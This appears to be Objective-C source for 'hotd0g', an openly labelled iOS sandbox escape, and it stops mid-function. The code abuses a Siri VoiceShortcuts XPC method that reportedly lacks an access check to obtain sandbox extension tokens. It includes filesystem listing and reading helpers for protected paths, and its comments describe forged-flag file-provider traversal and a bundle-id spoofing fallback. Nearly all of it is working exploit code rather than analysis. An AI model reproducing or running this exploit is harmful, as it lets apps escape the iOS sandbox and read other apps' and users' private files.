//
//  Hotd0gShim.m
//  hotd0g
//
//  Created by Simon Münch on 7/24/26.
//

/*
     hotd0g - A sandbox escape for iOS 15.0 - 27.3 (RC).
     Copyright (C) 2026 Simon Münch (lostfnm)

     This program is free software: you can redistribute it and/or modify
     it under the terms of the GNU General Public License as published by
     the Free Software Foundation, either version 3 of the License, or
     (at your option) any later version.

     This program is distributed in the hope that it will be useful,
     but WITHOUT ANY WARRANTY; without even the implied warranty of
     MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
     GNU General Public License for more details.

     You should have received a copy of the GNU General Public License
     along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

#import "Hotd0gShim.h"
#import "MCMBridge.h"
#import <FileProvider/FileProvider.h>
#import <dlfcn.h>
#import <dirent.h>
#import <sys/stat.h>
#import <unistd.h>
#import <errno.h>
#import <fcntl.h>
#import <sys/utsname.h>
#import <sys/sysctl.h>
#import <mach/mach.h>
#import <mach/task_info.h>
#import <mach/vm_region.h>
#import <mach-o/dyld.h>
#import <mach-o/loader.h>
#if __has_include(<ptrauth.h>)
#import <ptrauth.h>
#endif
#import <objc/message.h>
#import <objc/runtime.h>

/// build262：读自身 entitlements 用。csops 不在公开头文件里，声明一下直接调。
extern int csops(pid_t pid, unsigned int ops, void *useraddr, size_t usersize);

extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

@class FPSandboxingURLWrapper;

/// resolveBookmarkData: replies with THREE args (wrapper, bookmark, error). Matching the
/// exact signature matters — a bare (id) reply yields a misleading 4097/INTERRUPTED error.
@protocol HDVoiceShortcuts <NSObject>
- (void)getVoiceShortcutsWithCompletion:(void (^)(NSArray *shortcuts, NSError *error))completion;
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper, NSData *bookmark, NSError *error))completion;
@end

@protocol HDFileProviderDaemon <NSObject>
- (void)getDomainsForProviderIdentifier:(NSString *)provider
                      completionHandler:(void (^)(NSString *providerIdentifier, NSArray *domains, NSError *error))completion;
- (void)addDomain:(id)domain forProviderIdentifier:(NSString *)provider
        byImportingDirectoryAtURL:(NSURL *)url nonWrappedURL:(NSURL *)nonWrappedURL
        userAllowedDBDrop:(BOOL)allowed knownFolders:(NSArray *)knownFolders
        completionHandler:(void (^)(NSString *domainIdentifier, NSError *error))completion;
- (void)removeDomain:(id)domain completionHandler:(void (^)(NSError *error))completion;
- (void)extendSandboxForFileURL:(NSURL *)url fromProviderID:(NSString *)provider
    toConsumerID:(NSString *)consumer completionHandler:(void (^)(FPSandboxingURLWrapper *wrapper, NSError *error))completion;
- (void)extendBookmarkForFileURL:(NSURL *)url toConsumerID:(NSString *)consumer
    options:(NSUInteger)options completionHandler:(void (^)(NSData *bookmark, NSError *error))completion;
- (void)extendBookmarkForItemID:(id)itemID consumerID:(NSString *)consumer
    completionHandler:(void (^)(NSString *bookmarkableString, NSError *error))completion;
- (void)documentURLFromItemID:(id)itemID creatingPlaceholderIfMissing:(BOOL)create
    ignoreAlternateContentsURL:(BOOL)ignore
    completionHandler:(void (^)(FPSandboxingURLWrapper *wrapper, FPSandboxingURLWrapper *alternate, NSError *error))completion;
@end

#pragma mark - logging

/// build260：resolve 等待时长，默认 8 秒。UI 线程上调用时可以临时调短。
static double gResolveTimeout = 8.0;

static void (^gLog)(NSString *) = nil;
static id gConn = nil;
static id<HDVoiceShortcuts> gProxy = nil;

/// build258：指定只试某个服务名（诊断时由环境变量 VELLUM_HOTD0G_SERVICE 喂进来），
/// 这样换名字逐个验证不用重新出包。
static NSString *gServiceOverride = nil;
void hd_set_service_override(NSString *name) { gServiceOverride = [name copy]; }

/// Vellum build255: 连接生命周期跟踪。
/// 上游把 `getVoiceShortcuts` 当"连通性探针"，8s 没回复就直接判失败。但那个方法在
/// siriactionsd 里同样要过 VCAccessSpecifier 校验，第三方 App 被静默丢弃请求时
/// **不回复**；而真正要用的 `resolveBookmarkData` 恰恰是漏了校验的那个，会正常回复。
/// 所以这里把"探针没回复"和"连接真的断了"分开：只有 interruption / invalidation
/// 才算断，探针超时只记一笔，让后面的 resolve 自己去证。
static volatile BOOL gInterrupted = NO;
static volatile BOOL gInvalidated = NO;
static volatile NSUInteger gGeneration = 0;
static NSString *gLastXPCError = nil;
static NSString *gServiceUsed = nil;

void hd_set_logger(void (^log)(NSString *line)) { gLog = [log copy]; }

static void L(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    fprintf(stdout, "[hotd0g] %s\n", line.UTF8String ?: "(null)");
    fflush(stdout);
    NSLog(@"[hotd0g] %@", line);
    if (gLog) gLog(line);
}

static NSString *NormalizedPrivatePath(NSString *path) {
    return [path hasPrefix:@"/var/"] ? [@"/private" stringByAppendingString:path] : (path ?: @"");
}

#pragma mark - read-only filesystem primitives

static NSString *ModeString(mode_t m) {
    char s[11];
    switch (m & S_IFMT) {
        case S_IFDIR:  s[0] = 'd'; break;
        case S_IFLNK:  s[0] = 'l'; break;
        case S_IFREG:  s[0] = '-'; break;
        case S_IFSOCK: s[0] = 's'; break;
        case S_IFIFO:  s[0] = 'p'; break;
        case S_IFCHR:  s[0] = 'c'; break;
        case S_IFBLK:  s[0] = 'b'; break;
        default:       s[0] = '?'; break;
    }
    const char *rwx = "rwxrwxrwx";
    for (int i = 0; i < 9; i++) s[i + 1] = (m & (1 << (8 - i))) ? rwx[i] : '-';
    if (m & S_ISUID) s[3] = (m & S_IXUSR) ? 's' : 'S';
    if (m & S_ISGID) s[6] = (m & S_IXGRP) ? 's' : 'S';
    if (m & S_ISVTX) s[9] = (m & S_IXOTH) ? 't' : 'T';
    s[10] = 0;
    return @(s);
}

/// Counts entries without keeping them. -1 means opendir failed; errno is left set.
static int CountEntries(const char *p) {
    DIR *d = opendir(p);
    if (!d) return -1;
    int n = 0;
    struct dirent *e;
    while ((e = readdir(d))) {
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        n++;
    }
    closedir(d);
    return n;
}

/// Used by hd_status; `count` adds the opendir walk.
static NSDictionary *StatusCommon(NSString *path, BOOL count) {
    const char *p = path.fileSystemRepresentation;
    if (!p) return @{ @"exists": @NO, @"errnoValue": @(EINVAL), @"isDir": @NO,
                      @"readable": @NO, @"writable": @NO, @"listable": @NO,
                      @"entryCount": @(-1) };
    struct stat st;
    BOOL exists = (lstat(p, &st) == 0);
    int le = exists ? 0 : errno;
    BOOL isDir = NO;
    if (exists) {
        isDir = S_ISDIR(st.st_mode);
        if (S_ISLNK(st.st_mode)) {
            struct stat ts;
            if (stat(p, &ts) == 0) isDir = S_ISDIR(ts.st_mode);
        }
    }
    BOOL readable = (access(p, R_OK) == 0);
    BOOL writable = (access(p, W_OK) == 0);   // permission query only; writes nothing
    int n = count && isDir ? CountEntries(p) : -1;
    return @{ @"exists": @(exists), @"errnoValue": @(le), @"isDir": @(isDir),
              @"readable": @(readable), @"writable": @(writable),
              @"listable": @(count ? (n >= 0) : (readable && isDir)),
              @"entryCount": @(n),
              @"size": @(exists ? (unsigned long long)st.st_size : 0),
              @"modeString": exists ? ModeString(st.st_mode) : @"?????????",
              @"uid": @(exists ? st.st_uid : 0),
              @"gid": @(exists ? st.st_gid : 0),
              @"mtime": @(exists ? (double)st.st_mtimespec.tv_sec : 0) };
}

NSDictionary *hd_status(NSString *path) { return StatusCommon(path, YES); }

NSDictionary *hd_list(NSString *path) {
    const char *p = path.fileSystemRepresentation;
    DIR *d = p ? opendir(p) : NULL;
    if (!d) {
        int e = p ? errno : EINVAL;
        return @{ @"ok": @NO, @"errnoValue": @(e), @"entries": @[] };
    }
    NSMutableArray *out = [NSMutableArray array];
    struct dirent *e;
    int readError = 0;
    NSUInteger skippedNames = 0;
    for (;;) {
        errno = 0;
        e = readdir(d);
        if (!e) {
            readError = errno;
            break;
        }
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        NSString *name = @(e->d_name);
        if (!name) {
            skippedNames++;
            continue;
        }
        NSString *full = [path isEqualToString:@"/"]
            ? [@"/" stringByAppendingString:name]
            : [path stringByAppendingPathComponent:name];
        const char *fp = full.fileSystemRepresentation;

        struct stat st;
        BOOL haveStat = (fp && lstat(fp, &st) == 0);
        BOOL isLink = haveStat && S_ISLNK(st.st_mode);
        BOOL isDir  = haveStat && S_ISDIR(st.st_mode);
        NSString *linkTarget = nil;
        BOOL linkIsDir = NO;
        if (isLink) {
            char buf[PATH_MAX];
            ssize_t n = readlink(fp, buf, sizeof(buf) - 1);
            if (n > 0) { buf[n] = 0; linkTarget = @(buf); }
            struct stat ts;
            if (stat(fp, &ts) == 0) linkIsDir = S_ISDIR(ts.st_mode);
        }
        [out addObject:@{
            @"name": name,
            @"path": full,
            @"isDir": @(isDir),
            @"isLink": @(isLink),
            @"linkTarget": linkTarget ?: @"",
            @"linkIsDir": @(linkIsDir),
            @"size": @(haveStat ? (unsigned long long)st.st_size : 0),
            @"mode": @(haveStat ? st.st_mode : 0),
            @"modeString": haveStat ? ModeString(st.st_mode) : @"?????????",
            @"uid": @(haveStat ? st.st_uid : 0),
            @"gid": @(haveStat ? st.st_gid : 0),
            @"mtime": @(haveStat ? (double)st.st_mtimespec.tv_sec : 0),
            @"readable": @(fp && access(fp, R_OK) == 0),
            @"writable": @(fp && access(fp, W_OK) == 0),
            @"statted": @(haveStat),
        }];
    }
    closedir(d);
    if (readError)
        return @{ @"ok": @NO, @"complete": @NO, @"errnoValue": @(readError),
                  @"skippedNames": @(skippedNames), @"entries": out };
    [out sortUsingComparator:^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
        BOOL da = [a[@"isDir"] boolValue] || [a[@"linkIsDir"] boolValue];
        BOOL db = [b[@"isDir"] boolValue] || [b[@"linkIsDir"] boolValue];
        if (da != db) return da ? NSOrderedAscending : NSOrderedDescending;
        return [a[@"name"] localizedStandardCompare:b[@"name"]];
    }];
    return @{ @"ok": @YES, @"complete": @(skippedNames == 0),
              @"skippedNames": @(skippedNames), @"errnoValue": @0, @"entries": out };
}

NSDictionary *hd_read(NSString *path, unsigned long long offset, unsigned long long maxBytes) {
    const char *p = path.fileSystemRepresentation;
    int fd = p ? open(p, O_RDONLY) : -1;
    if (fd < 0) return @{ @"ok": @NO, @"errnoValue": @(p ? errno : EINVAL), @"size": @0 };
    struct stat st;
    unsigned long long size = (fstat(fd, &st) == 0) ? (unsigned long long)st.st_size : 0;
    if (offset && lseek(fd, (off_t)offset, SEEK_SET) < 0) {
        int e = errno; close(fd);
        return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @(size) };
    }
    NSMutableData *buf = [NSMutableData dataWithLength:(NSUInteger)maxBytes];
    ssize_t got = read(fd, buf.mutableBytes, (size_t)maxBytes);
    int e = (got < 0) ? errno : 0;
    close(fd);
    if (got < 0) return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @(size) };
    [buf setLength:(NSUInteger)got];
    return @{ @"ok": @YES, @"errnoValue": @0, @"size": @(size), @"data": buf };
}

#pragma mark - the bug

static NSString *TokenPreview(NSData *token) {
    NSMutableString *s = [NSMutableString string];
    const unsigned char *b = token.bytes;
    for (NSUInteger i = 0; i < MIN(token.length, (NSUInteger)320); i++) {
        if (b[i] >= 0x20 && b[i] < 0x7f) [s appendFormat:@"%c", b[i]];
        else [s appendFormat:@"\\x%02x", b[i]];
    }
    return s;
}

/// Reads the issued extension class straight out of the token. read-write is
/// checked FIRST because "read" is a prefix of "read-write".
static NSString *TokenClass(NSData *token) {
    NSString *s = [[NSString alloc] initWithData:token encoding:NSASCIIStringEncoding];
    if (!s) {
        NSMutableString *m = [NSMutableString string];
        const unsigned char *b = token.bytes;
        for (NSUInteger i = 0; i < token.length; i++)
            [m appendFormat:@"%c", (b[i] >= 0x20 && b[i] < 0x7f) ? b[i] : '.'];
        s = m;
    }
    if ([s containsString:@"com.apple.app-sandbox.read-write"]) return @"read-write";
    if ([s containsString:@"com.apple.app-sandbox.read"])       return @"read";
    if ([s containsString:@"com.apple.security.exception"])      return @"exception";
    return @"unknown";
}

static void LoadFrameworks(void) {
    const char *paths[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (int i = 0; i < 5; i++) {
        void *h = dlopen(paths[i], RTLD_NOW);
        L(@"dlopen %s -> %s", strrchr(paths[i], '/') + 1, h ? "ok" : dlerror());
    }
}

static NSLock *ConnectLock(void) {
    static NSLock *l;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ l = [NSLock new]; });
    return l;
}

/// 只认 XPC 自己的 interruption / invalidation —— 探针不回复不算断。
// 照抄上游 lostfnm/hotd0g 与 rooootdev/blobswap：interruptionHandler 只记日志，
// 不把连接判死。iOS 27.3 上 XPC 会在 resume 后立刻抛一次 INTERRUPTED，
// 但随后 resolveBookmarkData 仍能拿到 wrapper；旧版这里把它当断链重建，
// 结果每次导入都在 connect 阶段失败。
static BOOL ConnAlive(void) { return !gInvalidated; }

static NSString *XPCStateText(void) {
    if (gInvalidated) return @"invalidated";
    if (gInterrupted)  return @"interrupted";
    return @"alive";
}

#pragma mark - build256 · 让系统自己说出 mach 服务名

/// iOS 27 上 Siri / 快捷指令那一套改过名，硬编码 `com.apple.siri.VoiceShortcuts.xpc`
/// 会拿到 4097（NSXPCConnectionInterrupted = 服务端没有这个 job 或者 daemon 起来就断）。
/// LaunchDaemons 的 plist 是系统文件，普通 App 可读，里面写着真正的 MachServices 名字，
/// 所以这里直接问系统，不再靠猜。
static NSArray<NSDictionary *> *ScanLaunchDaemons(void) {
    NSMutableArray *out = [NSMutableArray array];
    NSArray<NSString *> *dirs = @[@"/System/Library/LaunchDaemons",
                                  @"/private/var/jb/Library/LaunchDaemons"];
    NSFileManager *fm = [NSFileManager defaultManager];
    for (NSString *dir in dirs) {
        NSArray<NSString *> *files = [fm contentsOfDirectoryAtPath:dir error:nil];
        if (!files.count) { L(@"catalog: %@ 列不出来（可能不存在）", dir); continue; }
        for (NSString *name in files) {
            if (![name hasSuffix:@".plist"]) continue;
            NSString *full = [dir stringByAppendingPathComponent:name];
            NSDictionary *pl = [NSDictionary dictionaryWithContentsOfFile:full];
            if (![pl isKindOfClass:[NSDictionary class]]) continue;
            NSMutableArray *machs = [NSMutableArray array];
            id m = pl[@"MachServices"];
            if ([m isKindOfClass:[NSDictionary class]]) {
                for (id key in [(NSDictionary *)m allKeys])
                    if ([key isKindOfClass:[NSString class]]) [machs addObject:key];
            }
            id prog = pl[@"Program"];
            if (!prog) {
                id args = pl[@"ProgramArguments"];
                if ([args isKindOfClass:[NSArray class]] && [args count]) prog = args[0];
            }
            [out addObject:@{ @"file": name,
                              @"label": [pl[@"Label"] description] ?: name,
                              @"mach": machs,
                              @"program": [prog description] ?: @"" }];
        }
    }
    return out;
}

/// 只留跟 shortcuts / Siri actions / voice shortcuts 有关的 daemon。
static NSArray<NSDictionary *> *ShortcutDaemons(void) {
    static NSArray *cached = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSMutableArray *hits = [NSMutableArray array];
        for (NSDictionary *d in ScanLaunchDaemons()) {
            NSString *blob = [[d[@"file"] description] lowercaseString];
            for (NSString *m in d[@"mach"])
                blob = [blob stringByAppendingString:[m lowercaseString]];
            blob = [blob stringByAppendingString:[[d[@"label"] description] lowercaseString]];
            if ([blob containsString:@"shortcut"] || [blob containsString:@"siriaction"]
                || [blob containsString:@"voiceshortcut"] || [blob containsString:@"siri.action"]) {
                [hits addObject:d];
            }
        }
        cached = [hits copy];
        L(@"catalog: 命中 %lu 个快捷指令相关 daemon", (unsigned long)hits.count);
        for (NSDictionary *d in hits) {
            NSString *mach = [(NSArray *)d[@"mach"] componentsJoinedByString:@" | "];
            L(@"catalog: %@ label=%@ program=%@ mach=%@",
              d[@"file"], d[@"label"], d[@"program"], mach.length ? mach : @"(无)");
        }
        if (!hits.count) L(@"catalog: 一个都没有 —— 这个系统上可能已经没有 siriactionsd");
    });
    return cached;
}

/// 候选服务名：先试上游那个，再试系统里扫到的真名。
///
/// build257：LaunchDaemons 那一步在沙盒里**不一定读得到**（读不到就扫不到东西），
/// 所以再补两个已知的旁名。macOS 上同一个 daemon 就同时挂了
/// `com.apple.siriactionsd.xpc`，iOS 27 改成这个名字的话这里能直接命中。
static NSArray<NSString *> *ReachableImageNames(void);   // build258，定义在文件末尾
static NSArray<NSString *> *CandidateServices(void) {
    // 诊断用：指定了名字就只试它，便于逐个排除。
    if (gServiceOverride.length) return @[gServiceOverride];
    NSMutableArray *names = [NSMutableArray arrayWithObjects:
                             @"com.apple.siri.VoiceShortcuts.xpc",
                             @"com.apple.siriactionsd.xpc",
                             @"com.apple.siri.actionprediction.xpc", nil];
    for (NSDictionary *d in ShortcutDaemons()) {
        for (NSString *m in d[@"mach"]) {
            if ([m isKindOfClass:[NSString class]] && ![names containsObject:m]) [names addObject:m];
        }
    }
    // build258：系统 plist 常常读不到，改从已加载镜像的字符串里补候选（最多 8 个）。
    NSArray<NSString *> *reachable = ReachableImageNames();
    for (NSString *m in reachable) {
        if (names.count >= 11) break;
        if (![names containsObject:m]) [names addObject:m];
    }
    return names;
}

/// 给界面看的一行摘要：扫到了几个 daemon、叫什么、机器上有没有。
static NSString *CatalogSummary(void) {
    NSArray<NSDictionary *> *hits = ShortcutDaemons();
    if (!hits.count) return @"系统里没扫到快捷指令相关 daemon（siriactionsd 可能已被移除）";
    NSMutableArray *parts = [NSMutableArray array];
    for (NSDictionary *d in hits) {
        NSArray *mach = d[@"mach"];
        NSString *prog = d[@"program"];
        BOOL exists = prog.length ? (access(prog.fileSystemRepresentation, F_OK) == 0) : NO;
        [parts addObject:[NSString stringWithFormat:@"%@%@%@",
                          d[@"label"],
                          mach.count ? [NSString stringWithFormat:@"（%@）", [mach componentsJoinedByString:@","]] : @"（无 mach）",
                          prog.length ? (exists ? @"" : @" ⚠️可执行文件不存在") : @""]];
    }
    return [parts componentsJoinedByString:@"；"];
}

/// 丢连接：先把全局指针摘掉再 invalidate，避免旧 handler 把新连接标成断。
static void CleanupConnection(void) {
    id dead = gConn; gConn = nil; gProxy = nil;
    gInterrupted = NO; gInvalidated = NO; gLastXPCError = nil;
    gGeneration++;
    @try { [dead invalidate]; } @catch (NSException *ex) { }
}

/// 建一条连接并装上状态钩子。viaMach 走 initWithMachServiceName:options:，
/// 否则走 initWithServiceName:（lookup 被拒时的第二条路）。
static BOOL OpenConnection(NSString *service, BOOL viaMach, Protocol *real, NSUInteger gen) {
    Class connCls = NSClassFromString(@"NSXPCConnection");
    if (!connCls) return NO;
    id conn = viaMach
        ? [[connCls alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:")
                               withObject:service withObject:nil]
        : [[connCls alloc] performSelector:NSSelectorFromString(@"initWithServiceName:")
                               withObject:service];
    if (!conn) return NO;

    NSXPCInterface *iface = real
        ? [NSXPCInterface interfaceWithProtocol:real]
        : [NSXPCInterface interfaceWithProtocol:@protocol(HDVoiceShortcuts)];
    [conn setRemoteObjectInterface:iface];
    [conn setInterruptionHandler:^{
        if (gen == gGeneration) gInterrupted = YES;
        L(@"!! INTERRUPTED");
    }];
    [conn setInvalidationHandler:^{
        if (gen == gGeneration) gInvalidated = YES;
        L(@"!! INVALIDATED");
    }];
    [conn resume];
    gConn = conn;
    gProxy = [conn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        gLastXPCError = [NSString stringWithFormat:@"%@ %ld %@", e.domain, (long)e.code, e.localizedDescription];
        L(@"proxy error: %@", gLastXPCError);
    }];
    return YES;
}

// ★ build273：连接逻辑**逐行照抄 M7C10**（WQHotd0gBridge.m 里的
//   wq_hd_connect / wq_hd_probe_connection）。
//
// 上游只有一条路，没有别的东西：
//   ① 服务名就一个：com.apple.siri.VoiceShortcuts.xpc
//   ② initWithMachServiceName:options:0 → setRemoteObjectInterface →
//      setInterruptionHandler / setInvalidationHandler → resume
//   ③ **resume 之后立刻**用「自己临时目录的 bookmark」调
//      resolveBookmarkData:completion: 探测，5 秒超时
//   ④ 只有它真的回了一个 wrapper 才算连上；失败且 code==4097 时
//      等 150ms 重试一次真实协议，再失败退本地协议再试一次
//
// 为什么要换掉旧版：旧版是「列 72 个候选服务名挨个建连接 + 静置 1.2 秒判活」，
// 全是我自己发明的。真机日志把后果写得很清楚：
//   xpc_connect ... -> alive → 静置 1.2s 后 interrupted → 之后每次调用 4097。
// 连接是 XPC 懒连接，反复 Open/Cleanup 会把全局 gConn 来回覆盖，最后留下的
// 是个死代理；静置更判不出死活。上游的做法是「发一个真请求」——这也是唯一
// 能判活的办法。
static BOOL ProbeResolveOnConn(id conn, NSData *bm, NSTimeInterval timeout,
                               NSString **outErr, NSInteger *outCode) {
    if (!conn) { if (outErr) *outErr = @"no connection"; return NO; }
    if (!bm.length) { if (outErr) *outErr = @"empty self bookmark"; return NO; }
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    __block BOOL replied = NO;
    __block NSError *xerr = nil;
    id proxy = [conn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        xerr = e;
        dispatch_semaphore_signal(sem);
    }];
    [(id<HDVoiceShortcuts>)proxy resolveBookmarkData:bm
                                          completion:^(FPSandboxingURLWrapper *wrapper, NSData *replyBM, NSError *error) {
        replied = YES;
        if (error && !xerr) xerr = error;
        dispatch_semaphore_signal(sem);
    }];
    BOOL timedOut = dispatch_semaphore_wait(
        sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(timeout * NSEC_PER_SEC))) != 0;
    if (outCode) *outCode = xerr ? xerr.code : (timedOut ? -1001 : (replied ? 0 : -1));
    if (outErr) {
        *outErr = timedOut
            ? @"resolveBookmarkData timeout (5s)"
            : (xerr ? [NSString stringWithFormat:@"%@ %ld %@", xerr.domain, (long)xerr.code,
                       xerr.localizedDescription ?: @""]
                    : (replied ? nil : @"resolveBookmarkData did not reply"));
    }
    return replied && !xerr;
}

NSDictionary *hd_connect(void) {
    NSLock *lock = ConnectLock();
    [lock lock];

    if (gConn && !ConnAlive()) {
        L(@"hd_connect: previous connection %@ -> rebuilding", XPCStateText());
        CleanupConnection();
    }
    if (gProxy && gConn) {
        [lock unlock];
        L(@"hd_connect: reusing the live connection");
        return @{ @"ok": @YES, @"alive": @YES, @"state": @"reused",
                  @"protocolReal": @(NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface") != nil),
                  @"control": @"reused", @"service": gServiceUsed ?: @"",
                  @"shortcutCount": @(-1), @"catalog": CatalogSummary() };
    }

    LoadFrameworks();
    Protocol *real = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    L(real ? @"interface built from REAL VCVoiceShortcutManagerXPCInterface"
           : @"WARNING: real protocol absent, using local declaration");

    // 上游就一个服务名。不再遍历候选 —— 那个遍历会把连接反复覆盖。
    NSString *svc = gServiceOverride.length ? gServiceOverride : @"com.apple.siri.VoiceShortcuts.xpc";

    // ★ build274：严格照抄上游 lostfnm/hotd0g 与 rooootdev/blobswap 的
    //   bs_connect —— 只建连接、装真实协议、resume、拿 proxy，然后直接用。
    //
    //   上游**没有**"临时目录 bookmark 探针"这一步。我们之前从 M7C10
    //   抄来的 ProbeResolveOnConn 在 iOS 27.3 上会先抛 INTERRUPTED/4097，
    //   连接还没真正用就被判死，prepareForWallpaper 直接失败，壁纸根本
    //   没走到 FPCarrier → 0x2070 伪造 → PhotosFileProvider 穿越那一步。
    //   真机日志：connect attempt 1/2/3 全 4097，但 siri=1、服务名存在。
    gGeneration++;
    if (!OpenConnection(svc, YES, real ?: nil, gGeneration)) {
        [lock unlock];
        L(@"hd_connect: OpenConnection returned NO");
        return @{ @"ok": @NO, @"alive": @NO, @"state": @"connect-failed",
                  @"protocolReal": @(real != nil), @"service": svc,
                  @"control": @"none", @"catalog": CatalogSummary(),
                  @"error": @"OpenConnection returned NO" };
    }
    gServiceUsed = svc;
    [lock unlock];
    L(@"xpc_connect %@ -> resumed", svc);
    return @{ @"ok": @YES, @"alive": @YES, @"state": @"resumed",
              @"protocolReal": @(real != nil), @"service": svc,
              @"control": @"none", @"shortcutCount": @(-1),
              @"siri": @(hd_siri_entitled()),
              @"catalog": CatalogSummary(),
              @"note": @"照抄上游：resume 后直接用 proxy，不做临时 bookmark 探针" };
}

/// 隔离探针：自己开一条一次性连接，问完就扔。
/// 目的只有一个 —— 验证「调 getVoiceShortcuts 会不会把连接弄死」，
/// 以及验证「这个方法的权限校验到底过不过」。主连接完全不受影响。
NSDictionary *hd_probe_voice_shortcuts(void) {
    LoadFrameworks();
    Protocol *real = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    NSString *svc = gServiceUsed.length ? gServiceUsed : @"com.apple.siri.VoiceShortcuts.xpc";
    Class connCls = NSClassFromString(@"NSXPCConnection");
    if (!connCls) return @{ @"ok": @NO, @"error": @"NSXPCConnection absent" };

    __block BOOL died = NO;
    __block NSString *why = nil;
    id conn = [[connCls alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:")
                                    withObject:svc withObject:nil];
    if (!conn) return @{ @"ok": @NO, @"error": @"isolated connection nil" };
    NSXPCInterface *iface = real ? [NSXPCInterface interfaceWithProtocol:real]
                                 : [NSXPCInterface interfaceWithProtocol:@protocol(HDVoiceShortcuts)];
    [conn setRemoteObjectInterface:iface];
    [conn setInterruptionHandler:^{ died = YES; why = @"interrupted"; }];
    [conn setInvalidationHandler:^{ died = YES; why = @"invalidated"; }];
    [conn resume];
    usleep(300 * 1000);
    if (died) {
        @try { [conn invalidate]; } @catch (NSException *ex) { }
        return @{ @"ok": @NO, @"diedBeforeCall": @YES, @"state": why ?: @"?",
                  @"error": @"这条一次性连接在调用之前就已经断了" };
    }

    id<HDVoiceShortcuts> proxy = [conn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        died = YES;
        why = [NSString stringWithFormat:@"%@ %ld", e.domain, (long)e.code];
    }];
    __block NSNumber *count = nil;
    __block NSString *xerr = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [proxy getVoiceShortcutsWithCompletion:^(NSArray *shortcuts, NSError *error) {
        if (shortcuts) count = @(shortcuts.count);
        if (error) xerr = [NSString stringWithFormat:@"%@ %ld", error.domain, (long)error.code];
        dispatch_semaphore_signal(sem);
    }];
    BOOL timedOut = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 3 * NSEC_PER_SEC)) != 0;
    usleep(300 * 1000);
    BOOL deadAfter = died;
    @try { [conn invalidate]; } @catch (NSException *ex) { }

    NSString *verdict;
    if (deadAfter) {
        verdict = [NSString stringWithFormat:
                   @"调用后连接被掐（%@）→ 证实：getVoiceShortcuts 会连坐整条连接，"
                   @"绝不能放在 grant 前面", why ?: @"?"];
    } else if (timedOut) {
        verdict = @"3 秒无回复但连接还在 → 权限校验静默丢弃，不影响后面的调用";
    } else {
        verdict = count ? [NSString stringWithFormat:@"正常回复，%@ 个快捷指令", count]
                        : [NSString stringWithFormat:@"回复错误 %@", xerr ?: @"(空)"];
    }
    return @{ @"ok": @(count != nil), @"diedAfterCall": @(deadAfter),
              @"timedOut": @(timedOut), @"state": why ?: @"alive",
              @"shortcutCount": count ?: @(-1), @"verdict": verdict };
}

NSDictionary *hd_connection_state(void) {
    return @{ @"alive": @(ConnAlive()), @"state": XPCStateText(),
              @"connected": @(gProxy != nil && gConn != nil),
              @"service": gServiceUsed ?: @"",
              @"catalog": CatalogSummary(),
              @"proxyError": gLastXPCError ?: @"" };
}

void hd_reset_connection(void) {
    NSLock *lock = ConnectLock();
    [lock lock];
    CleanupConnection();
    gServiceUsed = nil;
    [lock unlock];
}

void hd_set_resolve_timeout(double seconds) { gResolveTimeout = seconds; }

// ★ build267：MobileHouseArrest 后端的对外入口。
//   hotd0g 已被真机判死（siriactionsd 的 VCAccessSpecifier 以「缺
//   com.apple.developer.siri」拒收），而 ContainerManager 只认签名身份，
//   改 bundle id 就能拿到容器租约 —— 这是现在唯一确定能用的路。
//   见 MCMBridge.h 顶部的说明。
BOOL hd_mcm_ready(void) { return hd_mcm_active() && hd_mcm_framework_loaded(); }
NSString *hd_mcm_report(void) { return hd_mcm_status_text(); }

// ★ build271：本进程到底有没有拿到 com.apple.developer.siri。
//
// 这是 hotd0g 唯一的准入门票。三个能跑通的实现（M7C10 / blobswap / airbeep）
// 都要求它；我们的进程一直缺，所以 siriactionsd 的 allowConnection 恒为 0。
// 这里用 SecTask 在运行时问一次（和 daemon 判断「你是谁」走同一条路），
// 结果决定 hd_grant 走哪条后端：有 siri 就走 hotd0g（能覆盖 /private/var 全范围），
// 没有才退 MobileHouseArrest（只能覆盖容器）。
BOOL hd_siri_entitled(void) {
    static BOOL cached = NO;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        void *h = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_LAZY);
        if (!h) return;
        typedef void *(*HDCreateFn)(CFAllocatorRef);
        typedef CFTypeRef (*HDEntFn)(void *, CFStringRef, CFErrorRef *);
        HDCreateFn create = (HDCreateFn)dlsym(h, "SecTaskCreateFromSelf");
        HDEntFn entFn = (HDEntFn)dlsym(h, "SecTaskCopyValueForEntitlement");
        if (!create || !entFn) return;
        void *t = create(kCFAllocatorDefault);
        if (!t) return;
        CFTypeRef v = entFn(t, CFSTR("com.apple.developer.siri"), NULL);
        if (v) {
